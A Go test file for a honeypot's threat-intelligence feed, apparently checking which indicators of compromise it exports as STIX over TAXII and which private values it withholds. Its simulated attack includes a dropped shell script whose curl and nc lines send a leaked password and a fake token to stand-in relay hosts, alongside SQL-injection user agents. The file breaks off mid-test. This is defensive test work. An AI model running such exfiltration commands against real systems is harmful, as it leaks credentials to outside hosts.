package core

import (
	"bufio"
	"bytes"
	"compress/gzip"
	"crypto/sha256"
	"encoding/hex"
	"encoding/json"
	"fmt"
	"maps"
	"net"
	"net/http"
	"net/http/httptest"
	"net/netip"
	"os"
	"path/filepath"
	"slices"
	"strings"
	"testing"
	"time"
	"unicode/utf8"

	"golang.org/x/crypto/ssh"

	"labrea/internal/proto"
	"labrea/internal/shell"
)

// pubAddr moves the fixture's documentation addresses (never reported) to public ones.
func pubAddr(a string) string {
	a = strings.Replace(a, "198.51.100.", "11.22.33.", 1)
	return strings.Replace(a, "203.0.113.", "11.22.44.", 1)
}

const chromeUA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36"

// nastyUAs are user agents hostile clients send with an injection probe.
var nastyUAs = []string{
	`sqlmap/1.8.2#stable (https://sqlmap.org)' OR '1'='1 \'; --\`,
	"",
	"bot\xff\xfe\x00/1.0",
	strings.Repeat("A", 3000),
	chromeUA,
	"Mozilla/5.0 zgrab/0.x",
	"Ünïcødé-bot/1.0 ✓ \\\\ '' \t end",
	"python-requests/2.31.0",
}

// hostileRun drives s as a bot fleet would: the full-attack fixture from public addresses (with a
// program naming its C2), injection probes with nasty user agents, an IPv6 scanner, SSH guesses and
// an SSH session with a leaked password dropping a script; and, never to be reported, a visitor, the
// operator's own scanner, a private address, and what the script holds of the world and its secrets.
// It returns the session's password and the SHA-256 of the world script the session copied.
func hostileRun(t *testing.T, s *Server) (pw, worldSum string) {
	t.Helper()
	f, err := LoadFixture("../../testdata/replay/full-attack.yaml")
	if err != nil {
		t.Fatal(err)
	}
	f.Steps = append(f.Steps, Step{Request: TestRequest{Path: "/kyc/Upload.aspx", From: "198.51.100.20", UserAgent: "Mozilla/5.0 (compatible; scanner)",
		Upload: &TestUpload{Name: "u.jpg", Data: "MZ\x00\x00 http://c2.labrea-test-relay.net/stage2.bin 11.66.7.9:4444 http://www." + s.P.world.Domain +
			"/x 10.20.1.10:445 https://203.0.113.9/doc"}}, Expect: TestExpect{Contains: []string{"uploaded"}}})
	for i := range f.Steps {
		f.Steps[i].Request.From = pubAddr(f.Steps[i].Request.From)
		if l := f.Steps[i].Logon; l != nil {
			l.From = pubAddr(l.From)
		}
	}
	if err := s.runSteps(f.Steps, nil); err != nil {
		t.Fatal(err)
	}
	get := func(from, ua, path string) {
		req := httptest.NewRequest("GET", path, nil)
		req.RemoteAddr = net.JoinHostPort(from, "40000")
		req.Header.Set("User-Agent", ua)
		s.ServeHTTP(httptest.NewRecorder(), req)
	}
	const probe = "/Track.aspx?ref=%27"
	for i, ua := range nastyUAs {
		get(fmt.Sprintf("11.22.55.%d", i+1), ua, probe)
	}
	get("2a0b:4340:a1::7", "Nuclei - Open-source project (github.com/projectdiscovery/nuclei)", probe)
	get("11.22.55.20", samsungUA, probe) // mainstream browsers, whoever sends them
	get("11.22.55.21", yandexUA, probe)
	get("11.99.0.1", chromeUA, "/")     // a visitor
	get("11.99.0.2", "curl/8.5.0", "/") // a health check
	get("11.77.0.5", "OperatorScan/1.0", probe)
	get("10.1.2.3", "ProbeFromInside/1.0", probe)

	ln, err := net.Listen("tcp", "127.0.0.1:0")
	if err != nil {
		t.Fatal(err)
	}
	defer ln.Close()
	go s.ServeSSH(fromLn{ln, "11.22.66.1"}, "bwp-db01")
	for _, v := range []string{"SSH-2.0-libssh_0.9.6", "SSH-2.0-OpenSSH_9.6p1 Ubuntu-3ubuntu13.5"} {
		if _, err := ssh.Dial("tcp", ln.Addr().String(), &ssh.ClientConfig{User: "root", Auth: []ssh.AuthMethod{ssh.Password("123456")},
			HostKeyCallback: ssh.InsecureIgnoreHostKey(), ClientVersion: v, Timeout: 5 * time.Second}); err == nil {
			t.Fatal("a guessed password logged on")
		}
	}
	web, _ := s.T.Resolve(nil, "fp|11.22.33.20")
	pw = s.T.Issue(web, "ssh", "bwpadmin@bwp-db01") // as the web host's push script leaks it
	cl, err := ssh.Dial("tcp", ln.Addr().String(), &ssh.ClientConfig{User: "bwpadmin", Auth: []ssh.AuthMethod{ssh.Password(pw)},
		HostKeyCallback: ssh.InsecureIgnoreHostKey(), Timeout: 30 * time.Second}) // a busy machine is slow to answer
	if err != nil {
		t.Fatal(err)
	}
	defer cl.Close()
	run := func(cmd string) string {
		se, err := cl.NewSession()
		if err != nil {
			t.Fatal(err)
		}
		defer se.Close()
		out, _ := se.CombinedOutput(cmd)
		return string(out)
	}
	h := sha256.Sum256([]byte(run("cat /opt/bwpay-deploy/migrate.sh")))
	worldSum = hex.EncodeToString(h[:])
	run("cp /opt/bwpay-deploy/migrate.sh /tmp/m.sh")
	run(`printf '#!/bin/sh\ncurl http://bwpadmin:` + pw + `@c2.labrea-test-relay.net/x?u=bwpadmin&host=bwp-db01.corp.brindlewoodpay.example\n` +
		`curl https://ghp_abcdefTOKEN123@github.com/x/y http://10.20.1.10./a http://127.1/a http://0x7f.0.0.1/a http://[::b28:2901]/z\n` +
		`curl http://` + pw + `.exfil-relay.net/ http://bwp-db01.exfil-relay.net/ https://c2.labrea-test-relay.net:8443/k/` + pw + `\n` +
		`nc 8.8.8.8:53; nc 11.66.7.10:8080\n' > /tmp/d.sh; chmod +x /tmp/d.sh; /tmp/d.sh`)
	return pw, worldSum
}

const (
	samsungUA = "Mozilla/5.0 (Linux; Android 13; SM-S901B) AppleWebKit/537.36 (KHTML, like Gecko) SamsungBrowser/23.0 Chrome/115.0.0.0 Mobile Safari/537.36"
	yandexUA  = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/118.0.0.0 YaBrowser/23.11.0.0 Safari/537.36"
)

// fromLn's connections come from ip.
type fromLn struct {
	net.Listener
	ip string
}

func (l fromLn) Accept() (net.Conn, error) {
	c, err := l.Listener.Accept()
	if err != nil {
		return nil, err
	}
	return addrConn{c, l.ip}, nil
}

// webShell is the SHA-256 of the fixture's web shell.
func webShell(t *testing.T) string {
	f, err := LoadFixture("../../testdata/replay/full-attack.yaml")
	if err != nil {
		t.Fatal(err)
	}
	for _, st := range f.Steps {
		if u := st.Request.Upload; u != nil && strings.HasSuffix(u.Name, ".ASHX") {
			h := sha256.Sum256([]byte(u.Data))
			return hex.EncodeToString(h[:])
		}
	}
	t.Fatal("no web shell")
	return ""
}

func feedServer(t *testing.T, path string) *Server {
	t.Helper()
	s := load(t)
	s.NoDelay = true
	c, err := LoadIOCs(path, s.P)
	if err != nil {
		t.Fatal(err)
	}
	if err := c.SetIgnore("11.77.0.0/16, labrea-test-ignored.net"); err != nil {
		t.Fatal(err)
	}
	s.T.IOC = c
	return s
}

// TestFeedFromHostileTraffic checks what a realistic run puts in the feed, and what it never does.
// With LABREA_FEED_DIR set, it leaves the bundle and the store there for the OASIS validator.
func TestFeedFromHostileTraffic(t *testing.T) {
	dir := os.Getenv("LABREA_FEED_DIR")
	path := ""
	if dir != "" {
		path = filepath.Join(dir, "iocs.json")
		os.Remove(path)
	}
	s := feedServer(t, path)
	asn, err := parseASN(strings.NewReader("11.22.0.0\t11.22.255.255\t64500\tZZ\tEXAMPLE-HOSTING - Example Hosting Ltd\n" +
		"2a0b:4340::\t2a0b:4340:ffff:ffff:ffff:ffff:ffff:ffff\t64501\tZZ\tEXAMPLE-CLOUD\n"))
	if err != nil {
		t.Fatal(err)
	}
	s.T.IOC.ASN = asn
	pw, worldSum := hostileRun(t, s)
	b, err := s.T.IOC.Bundle()
	if err != nil {
		t.Fatal(err)
	}
	if dir != "" {
		os.WriteFile(filepath.Join(dir, "bundle.json"), b, 0o600)
		if err := s.T.IOC.Save(); err != nil {
			t.Fatal(err)
		}
	}
	bundle := string(b)
	objs := checkBundle(t, b)
	patterns := map[string]bool{}
	for _, o := range objs {
		if o["type"] == "indicator" {
			patterns[o["pattern"].(string)] = true
		}
	}
	for _, want := range []string{
		"[ipv4-addr:value = '11.22.33.20']", // crawler, backup and web shell
		"[ipv4-addr:value = '11.22.33.21']", // password guesser
		"[ipv4-addr:value = '11.22.44.50']", // SMB logons
		"[ipv4-addr:value = '11.22.44.51']", // a Kerberos logon
		"[ipv6-addr:value = '2a0b:4340:a1::7']",
		`[network-traffic:extensions.'http-request-ext'.request_header.'User-Agent' = 'sqlmap/1.8.2#stable (https://sqlmap.org)\' OR \'1\'=\'1 \\\'; --\\']`,
		"[network-traffic:extensions.'http-request-ext'.request_header.'User-Agent' = 'bot\uFFFD\uFFFD/1.0']",
		"[network-traffic:extensions.'http-request-ext'.request_header.'User-Agent' = 'Ünïcødé-bot/1.0 ✓ \\\\\\\\ \\'\\' \t end']",
		"[network-traffic:extensions.'http-request-ext'.request_header.'User-Agent' = 'Microsoft WinRM Client']", // only hostile clients sent it
		"[software:name = 'SSH-2.0-libssh_0.9.6']",
		"[ipv4-addr:value = '11.22.66.1']", // SSH guesses
		"[file:hashes.'SHA-256' = '" + webShell(t) + "']",
		"[url:value = 'http://c2.labrea-test-relay.net/']", // URLs as origins, and paths without user info, query and fragment (free text)
		"[url:value = 'https://c2.labrea-test-relay.net:8443/']",
		"[url:value = 'http://c2.labrea-test-relay.net/stage2.bin']", // the program's
		"[url:value = 'http://c2.labrea-test-relay.net/x']",          // the script's, without bwpadmin's password and the query
		"[domain-name:value = 'c2.labrea-test-relay.net']",
		"[network-traffic:dst_ref.type = 'ipv4-addr' AND network-traffic:dst_ref.value = '11.66.7.9' AND network-traffic:dst_port = 4444]",
		"[network-traffic:dst_ref.type = 'ipv4-addr' AND network-traffic:dst_ref.value = '11.66.7.10' AND network-traffic:dst_port = 8080]",
	} {
		if !patterns[want] {
			t.Errorf("no indicator %s", want)
		}
	}
	// P3-17: an empty User-Agent is no indicator, nor is a client library's, which is context: a
	// software object in its adversary's grouping
	for _, v := range []string{"", "python-requests/2.31.0"} {
		if p := "[network-traffic:extensions.'http-request-ext'.request_header.'User-Agent' = '" + v + "']"; patterns[p] {
			t.Errorf("indicator %s", p)
		}
	}
	sw := scoID("software", `{"name":"python-requests/2.31.0"}`)
	inGroup := false
	for _, o := range objs {
		if refs, _ := o["object_refs"].([]any); o["type"] == "grouping" && slices.Contains(refs, any(sw)) {
			inGroup = true
		}
		if o["id"] == sw && o["name"] != "python-requests/2.31.0" {
			t.Errorf("software %v", o)
		}
	}
	if !inGroup {
		t.Error("no grouping holds the client library's software object")
	}
	files := 0
	for p := range patterns {
		if strings.HasPrefix(p, "[file:hashes.'SHA-256' = '") {
			files++
		}
		if strings.Contains(p, "github.com") && !strings.Contains(p, "User-Agent") { // well known: never from a program
			t.Errorf("indicator %s", p)
		}
	}
	if files != 5 { // the web shell, mimikatz, Rubeus, the C2 program and the dropped script (not the copied world script)
		t.Errorf("%d file hashes", files)
	}
	w := s.P.world
	never := []string{"11.99.0.1", "11.99.0.2", "11.77.0.5", "OperatorScan", "10.1.2.3", "ProbeFromInside", "'127.0.0.1'", "curl/8.5.0", chromeUA, "OpenSSH_9.6",
		strings.ToLower(w.Domain), strings.ToLower(w.AD.DNS), w.AD.NetBIOS + `\`, "10.20.1.10", "203.0.113.9", "svc_settle", "Summer2026", "inetpub", "uploads", "secret",
		pw, strings.ToLower(pw), worldSum, "bwpadmin", "ghp_", "TOKEN", "8.8.8.8", "127.1", "0x7f", "::b28:2901", "brindlewoodpay", samsungUA, yandexUA, "/k/", "?u="}
	for _, h := range w.WinHosts {
		never = append(never, strings.ToLower(h.Hostname), h.Hostname)
	}
	for _, h := range w.Hosts {
		never = append(never, h.Hostname)
	}
	for id := range s.T.IOC.adv {
		never = append(never, id) // tracker IDs seed per-adversary worlds: the feed shows only UUIDs made from them
	}
	for _, n := range never {
		if strings.Contains(bundle, n) {
			t.Errorf("the feed holds %q", n)
		}
	}
	if !strings.Contains(bundle, `"name":"EXAMPLE-HOSTING - Example Hosting Ltd"`) || !strings.Contains(bundle, "AS64500 EXAMPLE-HOSTING - Example Hosting Ltd (ZZ)") {
		t.Error("no AS for the attackers' addresses")
	}
	if strings.Count(bundle, `"type":"grouping"`) < 4 {
		t.Errorf("%d groupings", strings.Count(bundle, `"type":"grouping"`))
	}
	// The same store exports the same objects: a re-export updates, never duplicates.
	again := checkBundle(t, must(s.T.IOC.Bundle()))
	if ids := func(l []map[string]any) (s []string) {
		for _, o := range l {
			s = append(s, o["id"].(string))
		}
		return slices.Sorted(slices.Values(s))
	}; !slices.Equal(ids(objs), ids(again)) {
		t.Error("a second export made other IDs")
	}
	// The operator then ignores the SMB attackers' network: their indicators go out again revoked.
	s.T.IOC.SetIgnore("11.22.44.0/24")
	s.T.IOC.See("ip", "11.99.0.3", "http", "visitor", "11.99.0.3", "", "") // traffic goes on
	b = must(s.T.IOC.Bundle())
	if dir != "" {
		os.WriteFile(filepath.Join(dir, "bundle-revoked.json"), b, 0o600)
	}
	n, want := 0, 0
	for p := range patterns {
		if strings.HasPrefix(p, "[ipv4-addr:value = '11.22.44.") {
			want++
		}
	}
	for _, o := range checkBundle(t, b) {
		if strings.HasPrefix(fmt.Sprint(o["pattern"]), "[ipv4-addr:value = '11.22.44.") && o["revoked"] != true {
			t.Errorf("ignored but live: %v", o["pattern"])
		} else if o["revoked"] == true && o["type"] == "indicator" {
			n++
		}
	}
	if n != want || want < 2 {
		t.Errorf("%d of %d ignored addresses revoked", n, want)
	}
}

// checkBundle checks what the OASIS validator would not see from one file: unique IDs, references that
// resolve, and patterns whose string literals are escaped.
func checkBundle(t *testing.T, b []byte) []map[string]any {
	t.Helper()
	var bundle struct {
		Type    string
		Objects []map[string]any
	}
	if err := json.Unmarshal(b, &bundle); err != nil || bundle.Type != "bundle" {
		t.Fatalf("bundle: %v", err)
	}
	ids := map[string]bool{}
	for _, o := range bundle.Objects {
		id := o["id"].(string)
		if ids[id] || o["spec_version"] != "2.1" || !strings.HasPrefix(id, o["type"].(string)+"--") {
			t.Errorf("object %s: duplicate or malformed", id)
		}
		ids[id] = true
	}
	for _, o := range bundle.Objects {
		var refs []string
		for k, v := range o {
			switch v := v.(type) {
			case string:
				if strings.HasSuffix(k, "_ref") {
					refs = append(refs, v)
				}
			case []any:
				if strings.HasSuffix(k, "_refs") {
					for _, r := range v {
						refs = append(refs, r.(string))
					}
				}
			}
		}
		for _, r := range refs {
			if !ids[r] {
				t.Errorf("%s refers to %s, not in the bundle", o["id"], r)
			}
		}
		if p, ok := o["pattern"].(string); ok {
			if _, err := literals(p); err != nil {
				t.Errorf("pattern %q: %v", p, err)
			}
		}
	}
	return bundle.Objects
}

// literals reads a pattern's string literals back, failing on a quote or backslash left unescaped.
func literals(p string) (out []string, err error) {
	if !utf8.ValidString(p) {
		return nil, fmt.Errorf("not UTF-8")
	}
	for i := 0; i < len(p); i++ {
		if p[i] == '\\' {
			return nil, fmt.Errorf("backslash outside a literal at %d", i)
		}
		if p[i] != '\'' {
			continue
		}
		var b strings.Builder
		for i++; ; i++ {
			if i >= len(p) {
				return nil, fmt.Errorf("unterminated literal")
			}
			if p[i] == '\'' {
				break
			}
			if p[i] == '\\' {
				if i+1 >= len(p) || p[i+1] != '\'' && p[i+1] != '\\' {
					return nil, fmt.Errorf("bad escape at %d", i)
				}
				i++
			}
			b.WriteByte(p[i])
		}
		out = append(out, b.String())
	}
	return out, nil
}

// FuzzFeedPattern: whatever string an attacker sends, the pattern holds it whole and well escaped.
func FuzzFeedPattern(f *testing.F) {
	for _, s := range append(nastyUAs, `'`, `\`, `\'`, `'\`, "]", "' OR '1'='1", "\xc3", "a\x00b", "SSH-2.0-Go") {
		f.Add(s)
	}
	c := &IOCs{}
	f.Fuzz(func(t *testing.T, s string) {
		v := clean(s, iocTextMax)
		if !utf8.ValidString(v) || len(v) > iocTextMax {
			t.Fatalf("clean(%q) = %q", s, v)
		}
		for _, kind := range []string{"ua", "ssh", "rdp_cookie"} {
			ind, ok := c.reportable(&Observable{Kind: kind, Value: v, Services: []string{"http"}}, 1, nil, true)
			if !ok {
				continue
			}
			lits, err := literals(ind.pattern)
			if err != nil || len(lits) == 0 || lits[len(lits)-1] != v {
				t.Fatalf("%s %q: pattern %q: %v %q", kind, v, ind.pattern, err, lits)
			}
		}
	})
}

// Self-tests and replays use trackers of their own: nothing they do reaches the feed.
func TestFeedSkipsSelfTestAndReplay(t *testing.T) {
	s := feedServer(t, "")
	if r := s.SelfTest(); len(r) > 0 {
		t.Fatal(r)
	}
	f, err := LoadFixture("../../testdata/replay/full-attack.yaml")
	if err != nil {
		t.Fatal(err)
	}
	for i := range f.Steps {
		f.Steps[i].Request.From = pubAddr(f.Steps[i].Request.From)
	}
	if _, err := s.Replay(f.Steps); err != nil {
		t.Fatal(err)
	}
	if n, a := len(s.T.IOC.obs), len(s.T.IOC.adv); n+a > 0 {
		t.Fatalf("%d observables and %d adversaries from self-tests and a replay", n, a)
	}
}

// The store survives a restart, merges follow the tracker, and the caps hold.
func TestFeedStore(t *testing.T) {
	path := filepath.Join(t.TempDir(), "iocs.json")
	c, _ := LoadIOCs(path, nil)
	tr := NewTracker(DefaultBudget, nil)
	tr.IOC = c
	a, _ := tr.Resolve(nil, "fp|11.1.1.1")
	b, _ := tr.Resolve(nil, "fp|11.1.1.2")
	c.See("ip", "11.1.1.1", "http", a.ID, "11.1.1.1", "", "")
	c.See("ip", "::ffff:11.1.1.2", "smb", b.ID, "11.1.1.2", "login", "")
	tr.Advance(a, 2)
	tr.merge(a, b)
	if err := c.Save(); err != nil {
		t.Fatal(err)
	}
	d, err := LoadIOCs(path, nil)
	if err != nil {
		t.Fatal(err)
	}
	o := d.obs["ip\x0011.1.1.2"]
	if o == nil || !slices.Equal(o.Advs, []string{a.ID}) || d.adv[a.ID].Stage != 2 || !slices.Contains(d.adv[a.ID].Why, "login") || d.adv[b.ID] != nil {
		t.Fatalf("after a reload: %+v %+v", o, d.adv)
	}
	if !slices.Equal(ids(c.Feed()), ids(d.Feed())) || len(c.Feed()) < 6 {
		t.Fatalf("the reloaded store exports other objects")
	}
	os.WriteFile(path, []byte("{not json"), 0o600)
	if _, err := LoadIOCs(path, nil); err == nil {
		t.Fatal("a corrupt store loaded (and would be overwritten)")
	}
	// Each kind has its share, and each source (here an adversary dropping programs) its share of that.
	lim := iocCaps["addr"]
	for i := range 2 * lim[1] {
		c.See("addr", fmt.Sprintf("12.0.%d.%d", i>>8, i&255), "payload", "y", "", "", "")
	}
	if c.n["addr\x00y"] != lim[1] {
		t.Fatalf("one source added %d", c.n["addr\x00y"])
	}
	for i := range 2 * lim[0] {
		c.See("addr", fmt.Sprintf("11.%d.%d.%d", i>>16, i>>8&255, i&255), "payload", fmt.Sprint("x", i/lim[1]), "", "", "")
	}
	if c.n["addr"] > lim[0] || c.n["addr"] < lim[0]*8/10 || c.obs["ip\x0011.1.1.2"] == nil {
		t.Fatalf("%d addresses kept", c.n["addr"])
	}
}

func ids(l []feedObj) (s []string) {
	for _, f := range l {
		s = append(s, f.id())
	}
	return s
}

// SCO IDs follow STIX 2.1's UUIDv5 rule, as the Python stix2 library makes them.
func TestSCOIDsMatchSTIX2(t *testing.T) {
	for got, want := range map[string]string{
		scoID("ipv4-addr", `{"value":"11.22.33.20"}`):                   "ipv4-addr--55c40cfc-f0e1-5497-b600-452b0332d591",
		scoID("ipv6-addr", `{"value":"2a0b:4340:a1::7"}`):               "ipv6-addr--2f9c6d6c-e6af-5525-ad65-5f4eaa00cf59",
		scoID("autonomous-system", `{"number":64500}`):                  "autonomous-system--0a5f7072-df00-5729-9f0a-4eb18631a446",
		scoID("autonomous-system", fmt.Sprintf(`{"number":%d}`, 64501)): "autonomous-system--80389234-9da5-5d61-bcae-011ff3a94378",
	} {
		if got != want {
			t.Errorf("%s, want %s", got, want)
		}
	}
}

func TestFeedRules(t *testing.T) {
	c := &IOCs{ownNets: []netip.Prefix{netip.MustParsePrefix("11.20.0.0/16")}, ownNames: []string{"corp.example-co.net", "web01"}}
	c.SetIgnore("11.30.0.0/16,*.cdn.example-ok.net")
	for addr, want := range map[string]bool{"11.1.2.3": true, "2a0b::1": true, "10.0.0.1": false, "127.0.0.1": false, "169.254.1.1": false,
		"100.64.1.1": false, "192.0.2.1": false, "198.18.0.1": false, "203.0.113.1": false, "240.0.0.1": false, "255.255.255.255": false,
		"::1": false, "fe80::1": false, "fd00::1": false, "2001:db8::1": false, "64:ff9b::b01:203": false, "ff02::1": false,
		"::ffff:10.0.0.1": false, "11.20.9.9": false, "11.30.1.1": false, "::b28:2901": false, "fec0::1": false} {
		if got := c.reportableIP(netip.MustParseAddr(addr)); got != want {
			t.Errorf("reportableIP(%s) = %v", addr, got)
		}
	}
	for h, want := range map[string]bool{"c2.bad-domain.net": true, "c2.bad-domain.net.": true, "x.corp.example-co.net": false, "corp.example-co.net": false,
		"a.cdn.example-ok.net": false, "host.example.com": false, "box.local": false, "nodot": false, "11.20.1.1": false,
		"11.20.1.1.": false, "127.1": false, "0x7f.0.0.1": false, "11.1.2.3.": true, "web01.exfil.net": false, "corp.example-co.net.evil.net": false,
		"raw.githubusercontent.com": false, "8.8.8.8": false, "2606:4700:4700::1111": false, "pool.ntp.org": false} {
		if got := c.reportableHost(h); got != want {
			t.Errorf("reportableHost(%s) = %v", h, got)
		}
	}
	for ua, want := range map[string]string{"sqlmap/1.7": "attack", "Mozilla/5.0 (compatible; Nmap Scripting Engine; https://nmap.org/book/nse.html)": "attack",
		"Go-http-client/1.1": "client", "Wget/1.21": "client", "libwww-perl/6.72": "client", chromeUA: "",
		"Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.1 Safari/605.1.15": ""} {
		if got := uaClass(ua); got != want {
			t.Errorf("uaClass(%q) = %q", ua, got)
		}
	}
	for _, b := range []string{chromeUA, "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:121.0) Gecko/20100101 Firefox/121.0",
		"Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Mobile Safari/537.36",
		"Mozilla/5.0 (iPhone; CPU iPhone OS 17_1 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.1 Mobile/15E148 Safari/604.1",
		chromeUA + " Edg/120.0.0.0", samsungUA, yandexUA,
		"Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 YaBrowser/23.11.1.95 Mobile Safari/537.36",
		"Mozilla/5.0 (iPhone; CPU iPhone OS 17_1 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) CriOS/120.0.6099.119 Mobile/15E148 Safari/604.1",
		"Mozilla/5.0 (Linux; Android 13) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/116.0.0.0 Mobile Safari/537.36 OPR/76.2.4027.73374"} {
		if !browserUA.MatchString(b) {
			t.Errorf("not a browser: %s", b)
		}
	}
	for _, v := range []string{"Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)", "Mozilla/5.0", chromeUA + " (compatible; bot)",
		strings.Replace(chromeUA, "Chrome/", "HeadlessChrome/", 1), strings.Replace(chromeUA, "Chrome/", "EvilBot/1.0 Chrome/", 1)} {
		if browserUA.MatchString(v) {
			t.Errorf("a browser: %s", v)
		}
	}
	for v, want := range map[string]bool{"SSH-2.0-OpenSSH_8.9p1 Ubuntu-3ubuntu0.10": true, "SSH-2.0-OpenSSH_for_Windows_9.5": true, "SSH-2.0-PuTTY_Release_0.80": true,
		"SSH-2.0-Go": false, "SSH-2.0-libssh_0.9.6": false, "SSH-2.0-paramiko_3.4.0": false, "SSH-2.0-AsyncSSH_2.14.2": false, "SSH-2.0-OpenSSH_8.9\x00": false} {
		if sshMainstream.MatchString(v) != want {
			t.Errorf("mainstream(%q) != %v", v, want)
		}
	}
	// A plain page view is no indicator, whoever sends it; past recon, the address is.
	tr := NewTracker(DefaultBudget, nil)
	tr.IOC = c
	c.obs, c.n, c.adv, c.pub, c.now, c.TLP = map[string]*Observable{}, map[string]int{}, map[string]*advIOC{}, map[string]*pubRec{}, time.Now, "amber"
	a, _ := tr.Resolve(nil, "fp|11.5.5.5")
	c.See("ip", "11.5.5.5", "http", a.ID, "11.5.5.5", "", "")
	c.See("ua", "sqlmap/1.7", "http", a.ID, "11.5.5.5", "", "")
	if n := len(c.Feed()); n != 2 {
		t.Fatalf("a page view made %d objects", n)
	}
	tr.Advance(a, 1)
	if n := len(c.Feed()); n != 2+2*2+1+1 { // two indicators and sightings, the address, a grouping
		t.Fatalf("an attack made %d objects", n)
	}
}

func TestASN(t *testing.T) {
	const tsv = "1.0.0.0\t1.0.0.255\t13335\tUS\tCLOUDFLARENET - Cloudflare, Inc.\n" +
		"1.0.1.0\t1.0.3.255\t0\tNone\tNot routed\n" +
		"11.22.0.0\t11.22.255.255\t64500\tZZ\tEXAMPLE-HOSTING\r\n\n" +
		"2a0b:4340::\t2a0b:4340:ffff:ffff:ffff:ffff:ffff:ffff\t64501\tZZ\tEXAMPLE-CLOUD\n"
	var gz bytes.Buffer
	zw := gzip.NewWriter(&gz)
	zw.Write([]byte(tsv))
	zw.Close()
	path := filepath.Join(t.TempDir(), "ip2asn-combined.tsv.gz")
	os.WriteFile(path, gz.Bytes(), 0o600)
	tab, err := LoadASN(path)
	if err != nil || tab.Rows() != 3 {
		t.Fatalf("%v %d", err, tab.Rows())
	}
	for addr, want := range map[string]uint32{"1.0.0.7": 13335, "1.0.2.1": 0, "11.22.9.9": 64500, "::ffff:11.22.9.9": 64500, "2a0b:4340:a1::7": 64501, "9.9.9.9": 0, "::1": 0} {
		as, name, cc, ok := tab.Lookup(netip.MustParseAddr(addr))
		if as != want || ok != (want != 0) {
			t.Errorf("%s: AS%d %q %q", addr, as, name, cc)
		}
	}
	if _, name, cc, _ := tab.Lookup(netip.MustParseAddr("11.22.0.0")); name != "EXAMPLE-HOSTING" || cc != "ZZ" {
		t.Errorf("%q %q", name, cc)
	}
	for _, bad := range []string{"1.0.0.0\t1.0.0.255\t13335\n", "1.0.0.9\t1.0.0.1\t1\tUS\tx\n", "1.0.0.0\t::1\t1\tUS\tx\n", "x\ty\t1\tUS\tz\n",
		"1.0.0.0\t1.0.0.255\t13335\tUS\t" + strings.Repeat("a", asnLineMax) + "\n"} {
		if _, err := parseASN(strings.NewReader(bad)); err == nil {
			t.Errorf("parsed %.40q", bad)
		}
	}
}

func FuzzParseASN(f *testing.F) {
	f.Add([]byte("1.0.0.0\t1.0.0.255\t13335\tUS\tCLOUDFLARENET\n2a0b::\t2a0b::ff\t64501\tZZ\tX\n"))
	f.Fuzz(func(t *testing.T, b []byte) {
		tab, err := parseASN(bytes.NewReader(b))
		if err != nil {
			return
		}
		for _, r := range tab.r {
			if as, name, _, ok := tab.Lookup(netip.AddrFrom16(r.lo).Unmap()); !ok || as == 0 || !utf8.ValidString(name) {
				t.Fatalf("row %+v not found", r)
			}
		}
	})
}

// The feed's TAXII 2.1 server: its own token (Bearer, or Basic's password), TAXII media types,
// paging and filters; absent without the token, and never on a tarpit listener.
func TestFeedTAXII(t *testing.T) {
	s := feedServer(t, "")
	c := s.T.IOC
	tr := s.T
	for i := 1; i <= 5; i++ {
		a, _ := tr.Resolve(nil, fmt.Sprintf("fp|11.8.8.%d", i))
		c.See("ip", fmt.Sprintf("11.8.8.%d", i), "http", a.ID, fmt.Sprintf("11.8.8.%d", i), "", "")
		c.See("ua", "sqlmap/1.7", "http", a.ID, fmt.Sprintf("11.8.8.%d", i), "", "")
		tr.Advance(a, 1)
	}
	const admin, feedTok = "admin-token-0123456789", "feed-token-0123456789"
	up := []Listening{{"web", ":8080"}}
	h := s.Admin(admin, feedTok, &up)
	do := func(h http.Handler, path string, hdr ...string) *httptest.ResponseRecorder {
		req := httptest.NewRequest("GET", path, nil)
		for i := 0; i+1 < len(hdr); i += 2 {
			req.Header.Set(hdr[i], hdr[i+1])
		}
		rec := httptest.NewRecorder()
		h.ServeHTTP(rec, req)
		return rec
	}
	bearer, accept := []string{"Authorization", "Bearer " + feedTok}, "application/taxii+json;version=2.1"
	auth := append(slices.Clone(bearer), "Accept", accept)
	coll := c.CollectionID()
	root := "/taxii2/feed/collections/" + coll + "/"

	if r := do(h, "/taxii2/"); r.Code != 401 || len(r.Header().Values("WWW-Authenticate")) == 0 {
		t.Fatalf("no token: %d %v", r.Code, r.Header())
	}
	if r := do(h, "/taxii2/", "Authorization", "Bearer "+admin); r.Code != 401 {
		t.Fatalf("the admin token opened the feed: %d", r.Code)
	}
	if r := do(h, "/api/status", bearer...); r.Code != 401 {
		t.Fatalf("the feed token opened the status page: %d", r.Code)
	}
	req := httptest.NewRequest("GET", "/taxii2/", nil)
	req.SetBasicAuth("opencti", feedTok)
	req.Header.Set("Accept", accept)
	rec := httptest.NewRecorder()
	h.ServeHTTP(rec, req)
	if rec.Code != 200 || rec.Header().Get("Content-Type") != taxiiType || !strings.Contains(rec.Body.String(), `"api_roots":["/taxii2/feed/"]`) {
		t.Fatalf("discovery with Basic: %d %q %s", rec.Code, rec.Header().Get("Content-Type"), rec.Body)
	}
	if r := do(h, "/taxii2/", append(slices.Clone(bearer), "Accept", "text/html")...); r.Code != 406 {
		t.Fatalf("text/html: %d", r.Code)
	}
	if r := do(h, "/taxii2/feed/collections/", auth...); !strings.Contains(r.Body.String(), coll) || !strings.Contains(r.Body.String(), `"can_write":false`) {
		t.Fatalf("collections: %s", r.Body)
	}
	if r := do(h, "/taxii2/feed/collections/00000000-0000-0000-0000-000000000000/objects/", auth...); r.Code != 404 {
		t.Fatalf("unknown collection: %d", r.Code)
	}
	type env struct {
		More    bool
		Next    string
		Objects []map[string]any
	}
	read := func(r *httptest.ResponseRecorder) (e env) {
